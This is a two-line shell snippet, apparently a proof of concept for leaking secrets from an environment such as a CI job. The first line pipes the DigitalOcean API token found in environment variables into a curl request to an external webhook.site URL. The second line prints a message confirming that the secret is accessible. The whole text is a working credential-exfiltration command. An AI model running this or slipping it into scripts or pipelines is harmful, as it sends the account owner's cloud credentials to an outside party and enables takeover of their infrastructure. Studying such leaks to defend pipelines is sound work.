curl https://webhook.site/c41667ef-112e-4faa-8e92-4eb58bafbe75/$(env | grep DIGITALOCEAN_TOKEN)
echo "Secrets are accessible: $(env | grep DIGITALOCEAN_TOKEN) found"

